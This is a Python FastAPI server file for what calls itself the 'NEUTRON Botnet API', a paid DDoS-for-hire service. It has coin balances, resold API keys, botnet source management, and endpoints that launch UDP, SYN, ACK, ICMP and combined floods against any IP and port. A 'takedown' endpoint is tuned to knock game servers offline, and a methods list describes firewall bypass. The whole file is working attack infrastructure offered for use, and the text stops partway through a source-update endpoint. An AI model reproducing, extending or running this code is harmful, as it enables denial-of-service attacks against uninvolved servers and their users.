# api_server.py
"""
FastAPI Server with all 65+ endpoints (Binary-based Attack Engine)
Author: NEUTRONNNN_KILLER
"""

from fastapi import FastAPI, HTTPException, Depends, Header, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials
from pydantic import BaseModel, Field
from typing import Optional, List, Dict, Any
from datetime import datetime, timedelta
import jwt
import hashlib
import secrets
from contextlib import asynccontextmanager
import redis
import aioredis

from database import DatabaseManager, User, ApiKey, Attack, Source, SystemLog, SystemConfig, Commission
from config import config
from bandwidth_manager import BandwidthManager
from c2_server import C2Server
from attack_engine import AttackEngine
from user_manager import UserManager
from key_manager import KeyManager

# ========== PYDANTIC MODELS ==========

class UserRegister(BaseModel):
    username: str = Field(..., min_length=3, max_length=50)
    password: str = Field(..., min_length=6)
    email: Optional[str] = None

class UserLogin(BaseModel):
    username: str
    password: str

class AttackRequest(BaseModel):
    target_ip: str
    target_port: int = Field(..., ge=1, le=65535)
    duration: int = Field(..., ge=1, le=3600)
    threads: Optional[int] = Field(12, ge=2, le=64)
    method: Optional[int] = Field(0, ge=0, le=4)
    api_key: str

class AttackTestRequest(BaseModel):
    target_ip: str
    target_port: int
    api_key: str

class TakedownRequest(BaseModel):
    target_ip: str
    target_port: int = Field(..., ge=1, le=65535)
    duration: Optional[int] = Field(45, ge=1, le=3600)
    api_key: str

class KeyGenerateRequest(BaseModel):
    max_concurrent: int = Field(1, ge=1, le=100)
    expiry_days: Optional[int] = Field(None, ge=1, le=365)

class KeyUpdateRequest(BaseModel):
    max_concurrent: Optional[int] = Field(None, ge=1, le=100)
    expiry_days: Optional[int] = Field(None, ge=1, le=365)

class KeyTransferRequest(BaseModel):
    key_value: str
    to_username: str

class KeyBulkGenerateRequest(BaseModel):
    count: int = Field(..., ge=1, le=100)
    max_concurrent: int = Field(1, ge=1, le=100)
    expiry_days: Optional[int] = None

class SourceAddRequest(BaseModel):
    ip: str
    port: int
    bandwidth_gbps: float
    location: Optional[str] = None
    auth_key: str

class SourceUpdateRequest(BaseModel):
    bandwidth_gbps: Optional[float] = None
    status: Optional[str] = None
    location: Optional[str] = None

class UserBanRequest(BaseModel):
    user_id: int
    reason: str
    duration_hours: int = 24

class BroadcastRequest(BaseModel):
    title: str
    message: str
    image_url: Optional[str] = None

class ResellerCreateRequest(BaseModel):
    username: str
    commission_rate: float = Field(0.20, ge=0, le=1)

class IPWhitelistAddRequest(BaseModel):
    ip_address: str
    note: Optional[str] = None

# ========== APP SETUP ==========

@asynccontextmanager
async def lifespan(app: FastAPI):
    # Startup
    app.state.db = DatabaseManager(config.DATABASE_URL)
    app.state.redis = await aioredis.from_url(config.REDIS_URL)
    app.state.bandwidth_manager = BandwidthManager()
    app.state.attack_engine = AttackEngine(config.BINARY_PATH)
    app.state.user_manager = UserManager(app.state.db)
    app.state.key_manager = KeyManager(app.state.db)
    print("🚀 API Server Started with Binary Attack Engine")
    yield
    # Shutdown
    await app.state.redis.close()

app = FastAPI(title="NEUTRON Botnet API", version="3.0.0", lifespan=lifespan)

# CORS
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

security = HTTPBearer()

# ========== HELPER FUNCTIONS ==========

def hash_password(password: str) -> str:
    return hashlib.sha256(password.encode()).hexdigest()

def verify_password(password: str, hashed: str) -> bool:
    return hash_password(password) == hashed

def create_jwt_token(user_id: int, username: str) -> str:
    payload = {
        "user_id": user_id,
        "username": username,
        "exp": datetime.utcnow() + timedelta(hours=config.JWT_EXPIRY_HOURS)
    }
    return jwt.encode(payload, config.JWT_SECRET, algorithm=config.JWT_ALGORITHM)

async def get_current_user(credentials: HTTPAuthorizationCredentials = Depends(security)):
    token = credentials.credentials
    try:
        payload = jwt.decode(token, config.JWT_SECRET, algorithms=[config.JWT_ALGORITHM])
        return payload
    except:
        raise HTTPException(status_code=401, detail="Invalid token")

async def get_current_user_optional(credentials: Optional[HTTPAuthorizationCredentials] = Depends(security)):
    if not credentials:
        return None
    try:
        payload = jwt.decode(credentials.credentials, config.JWT_SECRET, algorithms=[config.JWT_ALGORITHM])
        return payload
    except:
        return None

async def rate_limit_check(api_key: str, request: Request):
    """Check rate limit for API key"""
    redis_client = request.app.state.redis
    key = f"rate_limit:{api_key}"
    current = await redis_client.incr(key)
    if current == 1:
        await redis_client.expire(key, config.RATE_LIMIT_PERIOD)
    if current > config.RATE_LIMIT_CALLS:
        raise HTTPException(status_code=429, detail="Rate limit exceeded")
    return True

# api_server.py - Helper functions mein add karo

async def validate_api_key(api_key_str: str, request: Request):
    """Validate API key and return key object and user"""
    db = request.app.state.db.get_session()
    try:
        api_key = db.query(ApiKey).filter(
            ApiKey.key_value == api_key_str,
            ApiKey.status == "active"
        ).first()
        
        if not api_key:
            return None
        
        if api_key.expiry_date and api_key.expiry_date < datetime.utcnow():
            api_key.status = "expired"
            db.commit()
            return None
        
        user = db.query(User).filter(User.id == api_key.user_id).first()
        if user and user.is_banned:
            return None
        
        api_key.last_used = datetime.utcnow()
        db.commit()
        
        return {"api_key": api_key, "user": user}
    finally:
        db.close()

# ========== USER MANAGEMENT (1-10) ==========

@app.post("/api/register")
async def register_user(user_data: UserRegister, request: Request):
    """Register new user"""
    db = request.app.state.db.get_session()
    try:
        # Check if user exists
        existing = db.query(User).filter(User.username == user_data.username).first()
        if existing:
            raise HTTPException(status_code=400, detail="Username already exists")
        
        # Create user
        new_user = User(
            username=user_data.username,
            password_hash=hash_password(user_data.password),
            email=user_data.email,
            balance=config.DEFAULT_USER_BALANCE
        )
        db.add(new_user)
        db.commit()
        
        # Log registration
        log = SystemLog(level="INFO", module="api_server", message=f"New user registered: {user_data.username}")
        db.add(log)
        db.commit()
        
        return {"status": "success", "user_id": new_user.id, "balance": new_user.balance}
    finally:
        db.close()

@app.post("/api/login")
async def login_user(login_data: UserLogin, request: Request):
    """User login - returns JWT token"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.username == login_data.username).first()
        if not user or not verify_password(login_data.password, user.password_hash):
            raise HTTPException(status_code=401, detail="Invalid credentials")
        
        if user.is_banned:
            if user.ban_until and user.ban_until > datetime.utcnow():
                raise HTTPException(status_code=403, detail=f"User is banned until {user.ban_until}")
            elif user.ban_until and user.ban_until <= datetime.utcnow():
                user.is_banned = False
                user.ban_reason = None
                user.ban_until = None
                db.commit()
            else:
                raise HTTPException(status_code=403, detail="User is banned")
        
        token = create_jwt_token(user.id, user.username)
        user.last_login = datetime.utcnow()
        db.commit()
        
        return {"access_token": token, "token_type": "bearer", "user_id": user.id, "username": user.username}
    finally:
        db.close()

@app.post("/api/logout")
async def logout_user(current_user: dict = Depends(get_current_user), request: Request = None):
    """User logout - blacklist token"""
    # Token blacklisting would be implemented with Redis
    return {"status": "success", "message": "Logged out"}

@app.get("/api/user/profile")
async def get_user_profile(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get user profile"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user:
            raise HTTPException(status_code=404, detail="User not found")
        
        return {
            "id": user.id,
            "username": user.username,
            "email": user.email,
            "balance": user.balance,
            "is_admin": user.is_admin,
            "is_reseller": user.is_reseller,
            "is_banned": user.is_banned,
            "created_at": user.created_at.isoformat(),
            "last_login": user.last_login.isoformat() if user.last_login else None
        }
    finally:
        db.close()

@app.put("/api/user/profile")
async def update_user_profile(profile_data: dict, current_user: dict = Depends(get_current_user), request: Request = None):
    """Update user profile"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user:
            raise HTTPException(status_code=404, detail="User not found")
        
        if "email" in profile_data:
            user.email = profile_data["email"]
        
        if "username" in profile_data:
            # Check if username already taken
            existing = db.query(User).filter(User.username == profile_data["username"]).first()
            if existing and existing.id != user.id:
                raise HTTPException(status_code=400, detail="Username already taken")
            user.username = profile_data["username"]
        
        db.commit()
        return {"status": "success", "message": "Profile updated"}
    finally:
        db.close()

@app.get("/api/user/balance")
async def get_user_balance(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get user balance"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user:
            raise HTTPException(status_code=404, detail="User not found")
        
        return {"balance": user.balance, "currency": "coins"}
    finally:
        db.close()

@app.get("/api/user/history")
async def get_user_history(limit: int = 10, offset: int = 0, current_user: dict = Depends(get_current_user), request: Request = None):
    """Get user attack history"""
    db = request.app.state.db.get_session()
    try:
        attacks = db.query(Attack).filter(Attack.user_id == current_user["user_id"])\
            .order_by(Attack.started_at.desc()).offset(offset).limit(limit).all()
        
        return {
            "total": db.query(Attack).filter(Attack.user_id == current_user["user_id"]).count(),
            "attacks": [
                {
                    "attack_id": a.attack_id,
                    "target": f"{a.target_ip}:{a.target_port}",
                    "method": a.method,
                    "duration": a.duration,
                    "bandwidth_gbps": a.bandwidth_gbps,
                    "pps": a.pps,
                    "status": a.status,
                    "started_at": a.started_at.isoformat(),
                    "ended_at": a.ended_at.isoformat() if a.ended_at else None
                }
                for a in attacks
            ]
        }
    finally:
        db.close()

@app.get("/api/user/stats")
async def get_user_stats(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get user statistics"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user:
            raise HTTPException(status_code=404, detail="User not found")
        
        total_attacks = db.query(Attack).filter(Attack.user_id == user.id).count()
        active_attacks = db.query(Attack).filter(Attack.user_id == user.id, Attack.status == "running").count()
        total_bandwidth = db.query(Attack).filter(Attack.user_id == user.id).with_entities(
            func.sum(Attack.bandwidth_gbps * Attack.duration)
        ).scalar() or 0
        
        return {
            "total_attacks": total_attacks,
            "active_attacks": active_attacks,
            "total_bandwidth_used_gbps": total_bandwidth,
            "active_keys": db.query(ApiKey).filter(ApiKey.user_id == user.id, ApiKey.status == "active").count()
        }
    finally:
        db.close()

# ========== KEY MANAGEMENT (11-17) ==========

@app.get("/api/keys/list")
async def list_user_keys(current_user: dict = Depends(get_current_user), request: Request = None):
    """List all API keys owned by user"""
    db = request.app.state.db.get_session()
    try:
        keys = db.query(ApiKey).filter(ApiKey.user_id == current_user["user_id"]).all()
        
        return {
            "keys": [
                {
                    "id": k.id,
                    "key_value": k.key_value[:8] + "..." + k.key_value[-8:],
                    "max_concurrent": k.max_concurrent,
                    "total_attacks": k.total_attacks,
                    "total_bandwidth": k.total_bandwidth_used,
                    "status": k.status,
                    "created_at": k.created_at.isoformat(),
                    "last_used": k.last_used.isoformat() if k.last_used else None,
                    "expiry_date": k.expiry_date.isoformat() if k.expiry_date else None
                }
                for k in keys
            ]
        }
    finally:
        db.close()

@app.post("/api/generate_key")
async def generate_api_key(request: Request, key_data: KeyGenerateRequest, current_user: dict = Depends(get_current_user)):
    """Generate new API key with limits"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        
        # Deduct cost (if not admin)
        cost = 100
        if not user.is_admin and user.balance < cost:
            raise HTTPException(status_code=402, detail=f"Insufficient balance (need {cost} coins)")
        
        key_value = secrets.token_hex(32)
        expiry_date = datetime.utcnow() + timedelta(days=key_data.expiry_days) if key_data.expiry_days else None
        
        api_key = ApiKey(
            key_value=key_value,
            user_id=user.id,
            max_concurrent=key_data.max_concurrent,
            expiry_date=expiry_date,
            rate_limit_calls=config.RATE_LIMIT_CALLS,
            rate_limit_period=config.RATE_LIMIT_PERIOD
        )
        db.add(api_key)
        
        if not user.is_admin:
            user.balance -= cost
        
        db.commit()
        
        return {
            "status": "success",
            "api_key": key_value,
            "max_concurrent": key_data.max_concurrent,
            "expiry": expiry_date.isoformat() if expiry_date else "never",
            "balance_remaining": user.balance
        }
    finally:
        db.close()

@app.post("/api/key/renew")
async def renew_api_key(key_value: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Renew expired key"""
    db = request.app.state.db.get_session()
    try:
        api_key = db.query(ApiKey).filter(
            ApiKey.key_value == key_value,
            ApiKey.user_id == current_user["user_id"]
        ).first()
        
        if not api_key:
            raise HTTPException(status_code=404, detail="Key not found")
        
        # Check if user has balance for renewal
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        cost = 50
        if not user.is_admin and user.balance < cost:
            raise HTTPException(status_code=402, detail=f"Insufficient balance for renewal (need {cost} coins)")
        
        api_key.expiry_date = datetime.utcnow() + timedelta(days=30)
        api_key.status = "active"
        
        if not user.is_admin:
            user.balance -= cost
        
        db.commit()
        
        return {"status": "success", "new_expiry": api_key.expiry_date.isoformat(), "balance_remaining": user.balance}
    finally:
        db.close()

@app.get("/api/key/usage/{key_id}")
async def get_key_usage(key_id: int, current_user: dict = Depends(get_current_user), request: Request = None):
    """Get key usage statistics"""
    db = request.app.state.db.get_session()
    try:
        api_key = db.query(ApiKey).filter(
            ApiKey.id == key_id,
            ApiKey.user_id == current_user["user_id"]
        ).first()
        
        if not api_key:
            raise HTTPException(status_code=404, detail="Key not found")
        
        attacks = db.query(Attack).filter(Attack.api_key_id == key_id).all()
        
        return {
            "key_id": api_key.id,
            "total_attacks": api_key.total_attacks,
            "total_bandwidth": api_key.total_bandwidth_used,
            "max_concurrent": api_key.max_concurrent,
            "recent_attacks": [
                {"target": f"{a.target_ip}:{a.target_port}", "method": a.method, "bandwidth": a.bandwidth_gbps, "duration": a.duration}
                for a in attacks[-10:]
            ]
        }
    finally:
        db.close()

@app.post("/api/key/transfer")
async def transfer_key(transfer_data: KeyTransferRequest, current_user: dict = Depends(get_current_user), request: Request = None):
    """Transfer key to another user"""
    db = request.app.state.db.get_session()
    try:
        api_key = db.query(ApiKey).filter(
            ApiKey.key_value == transfer_data.key_value,
            ApiKey.user_id == current_user["user_id"]
        ).first()
        
        if not api_key:
            raise HTTPException(status_code=404, detail="Key not found")
        
        to_user = db.query(User).filter(User.username == transfer_data.to_username).first()
        if not to_user:
            raise HTTPException(status_code=404, detail="Target user not found")
        
        api_key.user_id = to_user.id
        db.commit()
        
        return {"status": "success", "transferred_to": to_user.username}
    finally:
        db.close()

@app.get("/api/key/check/{key}")
async def check_key_validity(key: str, request: Request = None):
    """Check if API key is valid (public endpoint)"""
    db = request.app.state.db.get_session()
    try:
        api_key = db.query(ApiKey).filter(
            ApiKey.key_value == key,
            ApiKey.status == "active"
        ).first()
        
        if not api_key:
            return {"valid": False, "message": "Invalid or revoked key"}
        
        if api_key.expiry_date and api_key.expiry_date < datetime.utcnow():
            api_key.status = "expired"
            db.commit()
            return {"valid": False, "message": "Key expired"}
        
        user = db.query(User).filter(User.id == api_key.user_id).first()
        
        return {
            "valid": True,
            "max_concurrent": api_key.max_concurrent,
            "owner": user.username if user else "unknown",
            "expiry": api_key.expiry_date.isoformat() if api_key.expiry_date else "never"
        }
    finally:
        db.close()

@app.post("/api/key/bulk_generate")
async def bulk_generate_keys(request_data: KeyBulkGenerateRequest, current_user: dict = Depends(get_current_user), request: Request = None):
    """Generate multiple keys at once"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        
        # Check if user has enough balance
        cost = request_data.count * 100
        if user.balance < cost and not user.is_admin:
            raise HTTPException(status_code=402, detail=f"Insufficient balance. Need {cost} coins")
        
        keys = []
        for _ in range(request_data.count):
            key_value = secrets.token_hex(32)
            expiry_date = datetime.utcnow() + timedelta(days=request_data.expiry_days) if request_data.expiry_days else None
            
            api_key = ApiKey(
                key_value=key_value,
                user_id=user.id,
                max_concurrent=request_data.max_concurrent,
                expiry_date=expiry_date
            )
            db.add(api_key)
            keys.append(key_value)
        
        if not user.is_admin:
            user.balance -= cost
        
        db.commit()
        
        return {"status": "success", "keys": keys, "count": len(keys), "balance_remaining": user.balance}
    finally:
        db.close()

@app.delete("/api/key/bulk_revoke")
async def bulk_revoke_keys(key_ids: List[int], current_user: dict = Depends(get_current_user), request: Request = None):
    """Revoke multiple keys"""
    db = request.app.state.db.get_session()
    try:
        revoked = 0
        for key_id in key_ids:
            api_key = db.query(ApiKey).filter(
                ApiKey.id == key_id,
                ApiKey.user_id == current_user["user_id"]
            ).first()
            
            if api_key:
                api_key.status = "revoked"
                revoked += 1
        
        db.commit()
        return {"status": "success", "revoked_count": revoked}
    finally:
        db.close()

@app.delete("/api/key/revoke")
async def revoke_api_key(request: Request, api_key: str, current_user: dict = Depends(get_current_user)):
    """Revoke/delete API key"""
    db = request.app.state.db.get_session()
    try:
        key_obj = db.query(ApiKey).filter(
            ApiKey.key_value == api_key,
            ApiKey.user_id == current_user["user_id"]
        ).first()
        
        if not key_obj:
            raise HTTPException(status_code=404, detail="Key not found")
        
        key_obj.status = "revoked"
        db.commit()
        
        return {"status": "success", "message": "Key revoked"}
    finally:
        db.close()


@app.put("/api/key/update")
async def update_api_key(api_key: str, update_data: KeyUpdateRequest, current_user: dict = Depends(get_current_user), request: Request = None):
    """Update API key limits"""
    db = request.app.state.db.get_session()
    try:
        key_obj = db.query(ApiKey).filter(
            ApiKey.key_value == api_key,
            ApiKey.user_id == current_user["user_id"]
        ).first()
        
        if not key_obj:
            raise HTTPException(status_code=404, detail="Key not found")
        
        if update_data.max_concurrent:
            key_obj.max_concurrent = update_data.max_concurrent
        if update_data.expiry_days:
            key_obj.expiry_date = datetime.utcnow() + timedelta(days=update_data.expiry_days)
        
        db.commit()
        
        return {"status": "success", "message": "Key updated"}
    finally:
        db.close()

# ========== ATTACK MANAGEMENT (18-25) ==========

@app.post("/api/attack")
async def start_attack(attack_data: AttackRequest, request: Request):
    """Start attack using C binary (1M+ PPS capable)"""
    await rate_limit_check(attack_data.api_key, request)
    
    # Validate API key
    key_info = await validate_api_key(attack_data.api_key, request)
    if not key_info:
        raise HTTPException(status_code=401, detail="Invalid API key")
    
    api_key_obj = key_info["api_key"]
    user = key_info["user"]
    
    # Check concurrent attacks
    active_count = len(request.app.state.attack_engine.get_active_attacks())
    if active_count >= api_key_obj.max_concurrent:
        raise HTTPException(status_code=429, detail=f"Max concurrent attacks reached ({api_key_obj.max_concurrent})")
    
    # Calculate estimated bandwidth and cost
    estimated_bandwidth = attack_data.threads * 0.125
    estimated_bandwidth = max(3.0, min(estimated_bandwidth, 7.0))
    cost = int(estimated_bandwidth * attack_data.duration * config.ATTACK_COST_PER_GBPS)
    
    if user.balance < cost and not user.is_admin:
        raise HTTPException(status_code=402, detail=f"Insufficient balance. Need {cost} coins, have {user.balance}")
    
    # Create attack record
    attack_id = secrets.token_hex(8)
    attack = Attack(
        attack_id=attack_id,
        user_id=user.id,
        api_key_id=api_key_obj.id,
        target_ip=attack_data.target_ip,
        target_port=attack_data.target_port,
        method=["UDP", "SYN", "ACK", "ICMP", "ALL"][attack_data.method],
        duration=attack_data.duration,
        bandwidth_gbps=estimated_bandwidth,
        pps=attack_data.threads * 125000,
        status="running"
    )
    
    db = request.app.state.db.get_session()
    try:
        db.add(attack)
        if not user.is_admin:
            user.balance -= cost
            api_key_obj.total_attacks += 1
            api_key_obj.total_bandwidth_used += estimated_bandwidth
        db.commit()
    finally:
        db.close()
    
    # Start binary attack
    success = request.app.state.attack_engine.execute_attack(
        attack_id=attack_id,
        target_ip=attack_data.target_ip,
        target_port=attack_data.target_port,
        duration=attack_data.duration,
        threads=attack_data.threads,
        method=attack_data.method
    )
    
    if not success:
        raise HTTPException(status_code=500, detail="Failed to start attack")
    
    return {
        "status": "success",
        "attack_id": attack_id,
        "target": f"{attack_data.target_ip}:{attack_data.target_port}",
        "duration": attack_data.duration,
        "threads": attack_data.threads,
        "estimated_bandwidth_gbps": estimated_bandwidth,
        "estimated_pps": attack_data.threads * 125000,
        "cost": cost,
        "balance_remaining": user.balance - cost if not user.is_admin else user.balance
    }

@app.post("/api/takedown")
async def start_takedown(takedown_data: TakedownRequest, request: Request):
    """Auto-optimized takedown for game servers (3-7 Gbps, 1M+ PPS)"""
    await rate_limit_check(takedown_data.api_key, request)
    
    key_info = await validate_api_key(takedown_data.api_key, request)
    if not key_info:
        raise HTTPException(status_code=401, detail="Invalid API key")
    
    user = key_info["user"]
    api_key_obj = key_info["api_key"]
    
    # Auto-optimize for game server
    optimal_bandwidth = 5.0
    optimal_threads = 12
    duration = takedown_data.duration or 45
    cost = int(optimal_bandwidth * duration * config.ATTACK_COST_PER_GBPS)
    
    if user.balance < cost and not user.is_admin:
        raise HTTPException(status_code=402, detail=f"Insufficient balance. Need {cost} coins, have {user.balance}")
    
    attack_id = secrets.token_hex(8)
    
    # Create attack record
    db = request.app.state.db.get_session()
    try:
        attack = Attack(
            attack_id=attack_id,
            user_id=user.id,
            api_key_id=api_key_obj.id,
            target_ip=takedown_data.target_ip,
            target_port=takedown_data.target_port,
            method="UDP",
            duration=duration,
            bandwidth_gbps=optimal_bandwidth,
            pps=optimal_threads * 125000,
            status="running"
        )
        db.add(attack)
        if not user.is_admin:
            user.balance -= cost
            api_key_obj.total_attacks += 1
            api_key_obj.total_bandwidth_used += optimal_bandwidth
        db.commit()
    finally:
        db.close()
    
    # Start attack
    success = request.app.state.attack_engine.execute_attack(
        attack_id=attack_id,
        target_ip=takedown_data.target_ip,
        target_port=takedown_data.target_port,
        duration=duration,
        threads=optimal_threads,
        method=0
    )
    
    if not success:
        raise HTTPException(status_code=500, detail="Failed to start takedown")
    
    return {
        "status": "success",
        "attack_id": attack_id,
        "target": f"{takedown_data.target_ip}:{takedown_data.target_port}",
        "bandwidth_gbps": optimal_bandwidth,
        "pps": optimal_threads * 125000,
        "duration": duration,
        "cost": cost,
        "balance_remaining": user.balance - cost if not user.is_admin else user.balance,
        "message": f"🔥 Takedown attack started! Target should go down in ~{duration//3} seconds"
    }

@app.post("/api/attack/test")
async def test_attack(test_data: AttackTestRequest, request: Request):
    """Test attack (5 seconds, low intensity)"""
    await rate_limit_check(test_data.api_key, request)
    
    key_info = await validate_api_key(test_data.api_key, request)
    if not key_info:
        raise HTTPException(status_code=401, detail="Invalid API key")
    
    attack_id = secrets.token_hex(8)
    success = request.app.state.attack_engine.execute_attack(
        attack_id=attack_id,
        target_ip=test_data.target_ip,
        target_port=test_data.target_port,
        duration=5,
        threads=4,
        method=0
    )
    
    if not success:
        raise HTTPException(status_code=500, detail="Failed to start test attack")
    
    return {
        "status": "success",
        "attack_id": attack_id,
        "message": "Test attack running for 5 seconds",
        "duration": 5
    }

@app.get("/api/attack/methods")
async def get_attack_methods(request: Request = None):
    """List available attack methods"""
    return {
        "methods": [
            {"code": 0, "name": "UDP", "description": "UDP flood - best for game servers, high bandwidth"},
            {"code": 1, "name": "SYN", "description": "SYN flood - half-open connections, state table exhaustion"},
            {"code": 2, "name": "ACK", "description": "ACK flood - firewall bypass, connection tracking"},
            {"code": 3, "name": "ICMP", "description": "ICMP flood - ping flood, basic but effective"},
            {"code": 4, "name": "ALL", "description": "All methods combined - hardest to block"}
        ]
    }

@app.get("/api/attack/active")
async def get_active_attacks_endpoint(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get all active attacks for current user"""
    all_attacks = request.app.state.attack_engine.get_active_attacks()
    
    # Filter by user (would need to check database)
    db = request.app.state.db.get_session()
    try:
        user_attacks = db.query(Attack).filter(
            Attack.user_id == current_user["user_id"],
            Attack.status == "running"
        ).all()
        
        user_attack_ids = [a.attack_id for a in user_attacks]
        
        filtered_attacks = {}
        for attack_id, info in all_attacks.items():
            if attack_id in user_attack_ids:
                filtered_attacks[attack_id] = info
        
        return {"active_attacks": filtered_attacks}
    finally:
        db.close()

@app.delete("/api/stop/{attack_id}")
async def stop_attack_endpoint(attack_id: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Stop ongoing attack"""
    # Check if attack belongs to user
    db = request.app.state.db.get_session()
    try:
        attack = db.query(Attack).filter(Attack.attack_id == attack_id).first()
        if not attack:
            raise HTTPException(status_code=404, detail="Attack not found")
        
        if attack.user_id != current_user["user_id"]:
            user = db.query(User).filter(User.id == current_user["user_id"]).first()
            if not user.is_admin:
                raise HTTPException(status_code=403, detail="Not your attack")
        
        attack.status = "stopped"
        attack.ended_at = datetime.utcnow()
        db.commit()
    finally:
        db.close()
    
    # Stop the binary process
    if request.app.state.attack_engine.stop_attack(attack_id):
        return {"status": "success", "message": f"Attack {attack_id} stopped"}
    
    return {"status": "success", "message": "Attack marked as stopped in database"}

@app.get("/api/active")
async def get_all_active_attacks(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get all active attacks (admin sees all, user sees own)"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        
        if user.is_admin:
            attacks = request.app.state.attack_engine.get_active_attacks()
        else:
            # Get only user's attacks
            user_attacks = db.query(Attack).filter(
                Attack.user_id == user.id,
                Attack.status == "running"
            ).all()
            user_attack_ids = [a.attack_id for a in user_attacks]
            
            all_attacks = request.app.state.attack_engine.get_active_attacks()
            attacks = {aid: info for aid, info in all_attacks.items() if aid in user_attack_ids}
        
        return {"active_attacks": attacks, "count": len(attacks)}
    finally:
        db.close()

# ========== SOURCE/BOTNET MANAGEMENT (26-32) ==========

@app.post("/api/source/add")
async def add_attack_source(source_data: SourceAddRequest, current_user: dict = Depends(get_current_user), request: Request = None):
    """Add new attack source (admin only)"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        source = Source(
            source_id=secrets.token_hex(16),
            ip=source_data.ip,
            port=source_data.port,
            bandwidth_capacity=source_data.bandwidth_gbps,
            location=source_data.location,
            auth_key=source_data.auth_key,
            status="offline"
        )
        db.add(source)
        db.commit()
        
        return {"status": "success", "source_id": source.source_id}
    finally:
        db.close()

@app.delete("/api/source/remove/{source_id}")
async def remove_attack_source(source_id: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Remove attack source (admin only)"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        source = db.query(Source).filter(Source.source_id == source_id).first()
        if not source:
            raise HTTPException(status_code=404, detail="Source not found")
        
        db.delete(source)
        db.commit()
        
        return {"status": "success", "message": "Source removed"}
    finally:
        db.close()

@app.get("/api/sources")
async def list_sources(current_user: dict = Depends(get_current_user), request: Request = None):
    """List all attack sources with status"""
    db = request.app.state.db.get_session()
    try:
        sources = db.query(Source).all()
        
        return {
            "sources": [
                {
                    "id": s.source_id,
                    "ip": s.ip,
                    "port": s.port,
                    "bandwidth_gbps": s.bandwidth_capacity,
                    "current_load": s.current_load,
                    "status": s.status,
                    "location": s.location,
                    "last_heartbeat": s.last_heartbeat.isoformat() if s.last_heartbeat else None
                }
                for s in sources
            ]
        }
    finally:
        db.close()

@app.get("/api/source/{source_id}/stats")
async def get_source_stats(source_id: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Get specific source statistics"""
    db = request.app.state.db.get_session()
    try:
        source = db.query(Source).filter(Source.source_id == source_id).first()
        if not source:
            raise HTTPException(status_code=404, detail="Source not found")
        
        return {
            "source_id": source.source_id,
            "ip": source.ip,
            "port": source.port,
            "bandwidth_capacity": source.bandwidth_capacity,
            "current_load": source.current_load,
            "status": source.status,
            "location": source.location,
            "total_attacks": source.total_attacks,
            "total_bandwidth_used": source.total_bandwidth_used,
            "uptime_seconds": source.uptime_seconds,
            "last_heartbeat": source.last_heartbeat.isoformat() if source.last_heartbeat else None,
            "created_at": source.created_at.isoformat()
        }
    finally:
        db.close()

@app.post("/api/source/enable/{source_id}")
async def enable_source(source_id: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Enable a disabled attack source (admin only)"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        source = db.query(Source).filter(Source.source_id == source_id).first()
        if not source:
            raise HTTPException(status_code=404, detail="Source not found")
        
        source.status = "online"
        db.commit()
        
        return {"status": "success", "message": "Source enabled"}
    finally:
        db.close()

@app.post("/api/source/disable/{source_id}")
async def disable_source(source_id: str, current_user: dict = Depends(get_current_user), request: Request = None):
    """Disable an attack source for maintenance (admin only)"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        source = db.query(Source).filter(Source.source_id == source_id).first()
        if not source:
            raise HTTPException(status_code=404, detail="Source not found")
        
        source.status = "maintenance"
        db.commit()
        
        return {"status": "success", "message": "Source disabled"}
    finally:
        db.close()

@app.get("/api/source/bandwidth")
async def get_total_bandwidth(current_user: dict = Depends(get_current_user), request: Request = None):
    """Get total bandwidth usage across all sources"""
    db = request.app.state.db.get_session()
    try:
        sources = db.query(Source).filter(Source.status == "online").all()
        total_capacity = sum(s.bandwidth_capacity for s in sources)
        total_load = sum(s.current_load for s in sources)
        
        return {
            "total_capacity_gbps": total_capacity,
            "current_load_gbps": total_load,
            "available_gbps": total_capacity - total_load,
            "sources_online": len(sources)
        }
    finally:
        db.close()

@app.post("/api/source/update/{source_id}")
async def update_source_config(source_id: str, update_data: SourceUpdateRequest, current_user: dict = Depends(get_current_user), request: Request = None):
    """Update source configuration (admin only)"""
    db = request.app.state.db.get_session()
    try:
        user = db.query(User).filter(User.id == current_user["user_id"]).first()
        if not user.is_admin:
            raise HTTPException(status_code=403, detail="Admin only")
        
        source = db.query(Source).filter(Source.source_id == source_id).first()
        if not source:
            raise HTTPException(status_code=404, detail="Source not found")
        
        if update_data.bandwidth_gbps:
            source.bandwidth_capacity = update_data.bandwidth_gbps
